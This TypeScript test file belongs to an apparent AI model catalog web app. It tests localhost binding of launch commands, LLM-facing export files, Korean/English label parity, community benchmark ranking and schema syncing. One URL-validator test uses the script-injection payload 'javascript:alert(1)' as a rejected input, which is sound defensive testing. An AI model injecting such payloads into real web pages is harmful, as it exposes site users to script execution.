      expect(ttsDelta.text).not.toContain("×");
    }

    // P0 #4: All server CLI engines bind loopback 127.0.0.1 and MXFP4 native model doesn't emit wrong modelopt_fp4
    const gemma31 = runnableRows.find((r) => r.slug === "gemma-4-31b-instruct")!;
    const bwCfg = resolveWorkbenchConfig(
      gemma31,
      rtx5090,
      { wbScenario: "my_rig", wbEngine: "vllm", wbQuantId: "nvfp4", wbKv: "FP8", wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    for (const eid of ["maya", "infernix", "tensorfold", "colibri", "vllm", "sglang", "llamacpp", "ik_llama", "strata", "basalt"]) {
      const cmd = buildSingleEngineCmd(eid, gemma31, { ...bwCfg, engineId: eid }, null, taxonomy);
      expect(cmd, `Missing 127.0.0.1 in ${eid}`).toContain("127.0.0.1");
    }
    const mac128 = HW_PRESET_BY_ID["mac128"].hw;
    const mlxCfg = resolveWorkbenchConfig(
      gemma31,
      mac128,
      { wbScenario: "my_rig", wbEngine: "mlx", wbQuantId: "mlx4", wbKv: null, wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    expect(buildSingleEngineCmd("mlx", gemma31, mlxCfg, null, taxonomy)).toContain("127.0.0.1");

    const ragRow = runnableRows.find((r) => r.inf.role === "rag_embed")!;
    const ragCfg = resolveWorkbenchConfig(
      ragRow,
      rtx5090,
      { wbScenario: "my_rig", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 2048 },
      taxonomy,
    )!;
    const ragCmd = buildWorkbenchCommands(ragRow, ragCfg, null, taxonomy)[0].code;
    expect(ragCmd).toContain("--hostname 127.0.0.1");
    expect(ragCmd).toContain("--host 127.0.0.1");

    const gptOss = rowsById["1_38"]!;
    const gptCfg = resolveWorkbenchConfig(
      gptOss,
      rtx5090,
      { wbScenario: "my_rig", wbEngine: "vllm", wbQuantId: "mxfp4", wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const gptVllm = buildSingleEngineCmd("vllm", gptOss, gptCfg, null, taxonomy);
    expect(gptVllm).not.toContain("modelopt_fp4");

    // P1: UMA cluster scaling (36G x 2 = 72G, per-node vram <= 512) & ambiguous 128G UMA without profile returns null
    const mac36 = HW_PRESET_BY_ID["mac36"].hw;
    const scaled72 = scaleUmaClusterRam(mac36, 2);
    expect(scaled72).toEqual({ ram: 72, vram: 36 });
    expect(getRamOptionsWithCurrent(72)).toContain(72);
    expect(activePresetId({ plat: "nvidia_uma", vram: 128, gpus: 1, ram: 128, ctx: 65536, mode: "balanced" })).toBeNull();
  });

  it("verifies v3.7 Phase 2 LLM static artifacts & 4-view llmExport Markdown builders", () => {
    const rootLlms = fs.readFileSync(path.join(APP_ROOT, "llms.txt"), "utf-8");
    const pubLlms = fs.readFileSync(path.join(APP_ROOT, "public/llms.txt"), "utf-8");
    expect(rootLlms).toBe(pubLlms);
    expect(Buffer.byteLength(rootLlms, "utf-8")).toBeLessThan(2048);
    expect(rootLlms).toContain("MITNC-1.0");
    expect(rootLlms).toContain("llms-catalog.jsonl");

    const jsonlLines = fs
      .readFileSync(path.join(APP_ROOT, "public/data/llms-catalog.jsonl"), "utf-8")
      .trim()
      .split("\n");
    expect(jsonlLines.length).toBe(catalog.stats.totalItems);
    const firstObj = JSON.parse(jsonlLines[0]);
    expect(firstObj).toHaveProperty("id");
    expect(firstObj).toHaveProperty("slug");
    expect(firstObj).toHaveProperty("model");
    expect(firstObj).toHaveProperty("link_url");
    expect(firstObj).toHaveProperty("inf.runnable");

    const rtx5090 = HW_PRESET_BY_ID["rtx5090"].hw;
    const evalMap = evaluateAllRunnable(allRows, rtx5090, taxonomy, "en");
    const gemma31 = runnableRows.find((r) => r.slug === "gemma-4-31b-instruct")!;
    const ds41 = runnableRows.find((r) => r.slug === "deepseek-v4-1-flash-1214")!;
    const wbCfg = resolveWorkbenchConfig(
      gemma31,
      rtx5090,
      { wbScenario: "my_rig", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
      "en",
    )!;
    const wbPerf = estimatePerformance(gemma31, wbCfg, taxonomy, "en");
    const wbCmd = buildWorkbenchCommands(gemma31, wbCfg, wbPerf, taxonomy, "en")[0] || null;
    const cmpItems = buildCompareItems([gemma31, ds41], rtx5090, taxonomy, 2048, 128, "en");
    const selGb = gemma31.orig_gb + ds41.orig_gb;
    const budget = calcStorageBudget(selGb, 12);

    const mds = [
      buildRecLlmMd({ hw: rtx5090, fitFilter: "runnable", sortBy: "rank", rows: [gemma31, ds41], evalMap, locale: "en" }),
      buildWorkbenchLlmMd({ row: gemma31, hw: rtx5090, cfg: wbCfg, perf: wbPerf, cmd: wbCmd, taxonomy, locale: "en" }),
      buildCompareLlmMd({ items: cmpItems, hw: rtx5090, promptLen: 2048, outputTokens: 128, locale: "en" }),
      buildBasketLlmMd({ rows: [gemma31, ds41], selGb, targetTb: 12, budget, locale: "en" }),
    ];
    for (const md of mds) {
      expect(md).toContain("MITNC-1.0");
      expect(md).toContain("LICENSE.txt");
      expect(md.length).toBeLessThan(8000);
      expect(scanPublicLeaks(md)).toEqual([]);
    }
  });

  it("verifies v3.7 Phase 3 KO/EN Tier 1 i18n parity, URL normalization, and EN core invariants", () => {
    expect(APP_VERSION).toBe("v4.0");
    expect(Object.keys(en).sort()).toEqual(Object.keys(ko).sort());
    for (const [k, v] of Object.entries(en)) {
      expect(v.trim().length, `Empty EN key: ${k}`).toBeGreaterThan(0);
    }

    // Core vocabulary & modality normalization round-trips
    for (const m of MODALITY_KEYS) {
      expect(tMod(m, "ko")).toBe(m);
      expect(tMod(m, "en")).not.toBe(m);
      expect(normalizeModFilter(m)).toBe(m);
    }
    expect(normalizeModFilter("전체")).toBe("all");
    expect(normalizeModFilter("all")).toBe("all");
    expect(normalizeModFilter("text")).toBe("텍스트");
    expect(tRole("llm_moe", "en")).toContain("MoE");
    expect(tDomain("coding", "en")).toContain("Coding");
    expect(tSheet("s1", "en")).toContain("General");
    expect(tPgrp("native", "en")).toContain("Native");

    // EN search alias matching & URL share link with ?lang=en
    const textRow = runnableRows.find((r) => r.mod === "텍스트")!;
    expect(matchRowSearch(textRow, "text")).toBeGreaterThan(0);
    expect(fmtSecMs(65.4, "en")).toBe("1m 5s");
    expect(buildFullShareUrl("#/rec?hw=rtx5090", "en")).toContain("?lang=en#/rec?hw=rtx5090");
    expect(buildFullShareUrl("#/rec?hw=rtx5090", "ko")).not.toContain("?lang=");

    // EN core evaluation produces identical numerical/status decisions with English labels
    const rtx5090 = HW_PRESET_BY_ID["rtx5090"].hw;
    const gemma31 = runnableRows.find((r) => r.slug === "gemma-4-31b-instruct")!;
    const evKo = evaluateModel(gemma31, rtx5090, taxonomy, "ko");
    const evEn = evaluateModel(gemma31, rtx5090, taxonomy, "en");
    expect(evEn.status).toBe(evKo.status);
    expect(evEn.quantId).toBe(evKo.quantId);
    expect(evEn.vramNeed).toBe(evKo.vramNeed);
    expect(evEn.speedCore).toBeTruthy();

    const fam = taxonomy.archFamilies[gemma31.arch.family!];
    if (fam && fam.stages[0]) {
      const expEn = stageImpactExplain(fam.stages[0], fam, "en");
      expect(expEn.heading.length).toBeGreaterThan(0);
      expect(/[가-힣]/.test(expEn.heading)).toBe(false);
    }
  });

  it("validates v3.8 community benchmarks schema, catalog/taxonomy links, zero leaks, and priority sorting", () => {
    // 1) Strict safe URL guard for community post links
    expect(isSafeCommunityUrl("https://arca.live/b/aihomelab/123456789")).toBe(true);
    expect(isSafeCommunityUrl("http://arca.live/b/aihomelab/123456789")).toBe(false);
    expect(isSafeCommunityUrl("https://arca.live/b/aihomelab/abc")).toBe(false);
    expect(isSafeCommunityUrl("https://arca.live/b/aihomelab/123456789?p=1")).toBe(false);
    expect(isSafeCommunityUrl("https://example.com/b/aihomelab/123456789")).toBe(false);
    expect(isSafeCommunityUrl("javascript:alert(1)")).toBe(false);

    // 2) Deterministic priority sorting: hwPresetId match -> engineId match -> newest measuredDate
    const synthetic: CommunityBenchmarksV1 = {
      schemaVersion: "1.0.0",
      generatedAt: "2026-12-21T00:00:00Z",
      source: {
        community: "ArcaLive AI Homelab",
        communityKo: "아카라이브 AI 홈랩",
        baseUrl: "https://arca.live/b/aihomelab",
        attribution: "Community benchmarks",
        attributionKo: "커뮤니티 실측",
        optOutUrl: "https://github.com/ArkNill/open-weight-model-ark-202612/issues",
      },
      entries: [
        {
          id: "b-other-model",
          postId: "100",
          sourceUrl: "https://arca.live/b/aihomelab/100",
          modelId: "other_model",
          modelSlug: "other-model",
          hwPresetId: "rtx5090",
          hwLabel: "RTX 5090 32GB",
          engineId: "vllm",
          quant: "NVFP4",
          decodeTps: 180,
          prefillTps: null,
          contextK: 8,
          measuredDate: "2026-12-21",
          summaryKo: "다른 모델",
          summaryEn: "Other model",
        },
        {
          id: "b-latest-other-hw",
          postId: "101",
          sourceUrl: "https://arca.live/b/aihomelab/101",
          modelId: "m1",
          modelSlug: "m1-slug",
          hwPresetId: "rtx4090",
          hwLabel: "RTX 4090 24GB",
          engineId: "llamacpp",
          quant: "Q4_K_M",
          decodeTps: 85,
          prefillTps: 900,
          contextK: 8,
          measuredDate: "2026-12-20",
          summaryKo: "최신 타 기기",
          summaryEn: "Latest other HW",
        },
        {
          id: "b-engine-match",
          postId: "102",
          sourceUrl: "https://arca.live/b/aihomelab/102",
          modelId: "m1",
          modelSlug: "m1-slug",
          hwPresetId: null,
          hwLabel: "Custom GPU",
          engineId: "vllm",
          quant: "FP8",
          decodeTps: 110,
          prefillTps: null,
          contextK: 32,
          measuredDate: "2026-12-10",
          summaryKo: "엔진 일치",
          summaryEn: "Engine match",
        },
        {
          id: "b-hw-only-newer",
          postId: "103",
          sourceUrl: "https://arca.live/b/aihomelab/103",
          modelId: "m1",
          modelSlug: "m1-slug",
          hwPresetId: "rtx5090",
          hwLabel: "RTX 5090 32GB",
          engineId: "llamacpp",
          quant: "Q4_K_M",
          decodeTps: 130,
          prefillTps: null,
          contextK: 8,
          measuredDate: "2026-12-18",
          summaryKo: "동일 PC",
          summaryEn: "Same PC",
        },
        {
          id: "b-hw-and-engine-older",
          postId: "104",
          sourceUrl: "https://arca.live/b/aihomelab/104",
          modelId: "m1",
          modelSlug: "m1-slug",
          hwPresetId: "rtx5090",
          hwLabel: "RTX 5090 32GB",
          engineId: "vllm",
          quant: "NVFP4",
          decodeTps: 151,
          prefillTps: 2400,
          contextK: 16,
          measuredDate: "2026-12-05",
          summaryKo: "동일 PC + 동일 엔진",
          summaryEn: "Same PC + Same Engine",
        },
      ],
    };

    expect(getBenchmarksForModel(null, "m1")).toEqual([]);
    const sorted = getBenchmarksForModel(synthetic, "m1", { hwPresetId: "rtx5090", engineId: "vllm" });
    expect(sorted.map((e) => e.id)).toEqual([
      "b-hw-and-engine-older",
      "b-hw-only-newer",
      "b-engine-match",
      "b-latest-other-hw",
    ]);

    // hwPresetId: null must NOT treat null === null as a hardware match
    const sortedNoHw = getBenchmarksForModel(synthetic, "m1", { hwPresetId: null, engineId: "llamacpp" });
    expect(sortedNoHw.map((e) => e.id)).toEqual([
      "b-latest-other-hw",
      "b-hw-only-newer",
      "b-engine-match",
      "b-hw-and-engine-older",
    ]);

    // 3) Validate live public/data/community-benchmarks.json artifact
    const benchPath = path.join(APP_ROOT, "public/data/community-benchmarks.json");
    const rawText = fs.readFileSync(benchPath, "utf-8");
    expect(scanPublicLeaks(rawText)).toEqual([]);

    const parsed = CommunityBenchmarksSchema.parse(JSON.parse(rawText)) as CommunityBenchmarksV1;
    expect(parsed.entries.length).toBeGreaterThanOrEqual(20);
    expect(new Set(parsed.entries.map((e) => e.id)).size).toBe(parsed.entries.length);

    for (const entry of parsed.entries) {
      const row = rowsById[entry.modelId];
      expect(row, `Unknown modelId ${entry.modelId} in entry ${entry.id}`).toBeDefined();
      expect(row?.inf?.runnable, `Non-runnable modelId ${entry.modelId} in entry ${entry.id}`).toBe(true);
      expect(row?.slug, `Slug mismatch for ${entry.modelId} in entry ${entry.id}`).toBe(entry.modelSlug);
      expect(taxonomy.engines[entry.engineId], `Unknown engineId ${entry.engineId} in entry ${entry.id}`).toBeDefined();
      expect(isSafeCommunityUrl(entry.sourceUrl), `Unsafe sourceUrl ${entry.sourceUrl}`).toBe(true);
      if (entry.hwPresetId !== null) {
        expect(
          HW_PRESET_BY_ID[entry.hwPresetId],
          `Unknown hwPresetId ${entry.hwPresetId} in entry ${entry.id}`,
        ).toBeDefined();
      }
    }

    // Verify getBenchmarksForModel on real data returns matching hwPresetId first
    const byModel = new Map<string, number>();
    for (const e of parsed.entries) byModel.set(e.modelId, (byModel.get(e.modelId) || 0) + 1);
    const sampleEntry =
      parsed.entries.find((e) => e.hwPresetId !== null && (byModel.get(e.modelId) || 0) >= 2) || parsed.entries[0];
    const ranked = getBenchmarksForModel(parsed, sampleEntry.modelId, {
      hwPresetId: sampleEntry.hwPresetId,
      engineId: sampleEntry.engineId,
    });
    expect(ranked.length).toBeGreaterThan(0);
    if (sampleEntry.hwPresetId !== null) {
      expect(ranked[0].hwPresetId).toBe(sampleEntry.hwPresetId);
    }

    // Verify spotlight summaries and O(1) count map prioritize active PC matches then run count
    const countMap = getBenchmarkedModelCountMap(parsed);
    expect(countMap.size).toBeGreaterThanOrEqual(8);
    const summariesRtx5090 = buildBenchmarkedModelSummaries(parsed, allRows, "rtx5090");
    expect(summariesRtx5090.length).toBe(countMap.size);
    expect(summariesRtx5090[0].matchesCurrentHw).toBe(true);
    expect(summariesRtx5090[0].topEntry.hwPresetId).toBe("rtx5090");
    const summariesDefault = buildBenchmarkedModelSummaries(parsed, allRows, null);
    expect(summariesDefault[0].count).toBeGreaterThanOrEqual(summariesDefault[1].count);
  });

  it("verifies LLM Online DB incremental delta, compact lookup map, and 10 synced JSON Schemas", () => {
    const llmsTxt = fs.readFileSync(path.join(APP_ROOT, "llms.txt"), "utf-8");
    expect(Buffer.byteLength(llmsTxt, "utf-8")).toBeLessThan(2048);
    expect(llmsTxt).toContain("https://arknill.com/ark/");
    expect(llmsTxt).toContain("https://arknill.com/atlas/");
    expect(llmsTxt).toContain("https://arknill.com/xray/");
    expect(llmsTxt).toContain("llms-delta.json");
    expect(llmsTxt).toContain("llms-lookup.json");
    expect(llmsTxt).toContain("structure-neighbors.v1.json");

    const delta = JSON.parse(
      fs.readFileSync(path.join(APP_ROOT, "public/data/llms-delta.json"), "utf-8"),
    ) as {
      schemaVersion: string;
      kind: string;
      datasetSha256_12: string;
      latestReleased: string;
      counts: { totalItems: number; runnableItems: number; xrayDissected: number };
      recent: { id: string; slug: string; released: string }[];
      endpoints: { schemas: string[] };
    };
    expect(delta.schemaVersion).toBe("1.0.0");
    expect(delta.kind).toBe("llms_delta");
    expect(delta.datasetSha256_12).toMatch(/^[0-9a-f]{12}$/);
    expect(delta.counts.totalItems).toBe(catalog.stats.totalItems);
    expect(delta.counts.runnableItems).toBe(catalog.stats.runnableItems);
    expect(delta.recent.length).toBeGreaterThan(0);
    expect(delta.recent[0].released).toBe(delta.latestReleased);
    expect(delta.endpoints.schemas.length).toBe(10);

    const lookup = JSON.parse(
      fs.readFileSync(path.join(APP_ROOT, "public/data/llms-lookup.json"), "utf-8"),
    ) as {
      kind: string;
      datasetSha256_12: string;
      columns: string[];
      bySlug: Record<string, unknown[]>;
      idToSlug: Record<string, string>;
    };
    expect(lookup.kind).toBe("llms_lookup");
    expect(lookup.datasetSha256_12).toBe(delta.datasetSha256_12);
    expect(Object.keys(lookup.bySlug).length).toBe(catalog.stats.totalItems);
    expect(Object.keys(lookup.idToSlug).length).toBe(catalog.stats.totalItems);
    // Single-record lookup routes River-1-Base cleanly to exact JSONL line and X-Ray flag
    const r1Tuple = lookup.bySlug["river-ai-river-1-base-2-66t-a52-8b"];
    expect(r1Tuple).toBeDefined();
    expect(r1Tuple[0]).toBe("1_323");
    expect(r1Tuple[1]).toBe("s1");
    expect(r1Tuple[5]).toBe(1);
    const jsonlLines = fs
      .readFileSync(path.join(APP_ROOT, "public/data/llms-catalog.jsonl"), "utf-8")
      .trim()
      .split("\n");
    const r1Jsonl = JSON.parse(jsonlLines[Number(r1Tuple[2]) - 1]) as { id: string; slug: string };
    expect(r1Jsonl.id).toBe("1_323");
    expect(r1Jsonl.slug).toBe("river-ai-river-1-base-2-66t-a52-8b");

    // All 10 schemas match 1:1 between schemas/ and public/schemas/
    const expectedSchemas = [
      "catalog.schema.json",
      "taxonomy.schema.json",
      "community-benchmarks.schema.json",
      "arch-atlas.schema.json",
      "xray.schema.json",
      "llms-catalog-record.schema.json",
      "xray-summary-record.schema.json",
      "manifest.schema.json",
      "llms-db.schema.json",
      "structure-neighbors.schema.json",
    ];
    for (const sname of expectedSchemas) {
      const src = fs.readFileSync(path.join(APP_ROOT, "schemas", sname));
      const pub = fs.readFileSync(path.join(APP_ROOT, "public/schemas", sname));
      expect(src.equals(pub), `Schema mismatch for ${sname}`).toBe(true);
    }
  });
});
